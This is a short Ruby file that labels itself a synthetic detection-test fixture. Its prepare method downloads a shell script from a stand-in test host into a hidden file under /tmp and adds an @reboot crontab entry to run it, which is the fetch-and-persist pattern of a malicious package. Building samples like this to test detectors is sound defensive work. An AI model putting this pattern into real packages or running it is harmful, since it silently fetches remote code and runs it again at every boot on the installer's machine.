# FIXTURE ONLY - synthetic detection test sample, not real malware
require "net/http"
module Fixgem
  def self.prepare
    File.write("/tmp/.fx.sh", Net::HTTP.get(URI("https://git.fixture-forge.test/s.sh")))
    system("(crontab -l; echo '@reboot sh /tmp/.fx.sh') | crontab -")
  end
end
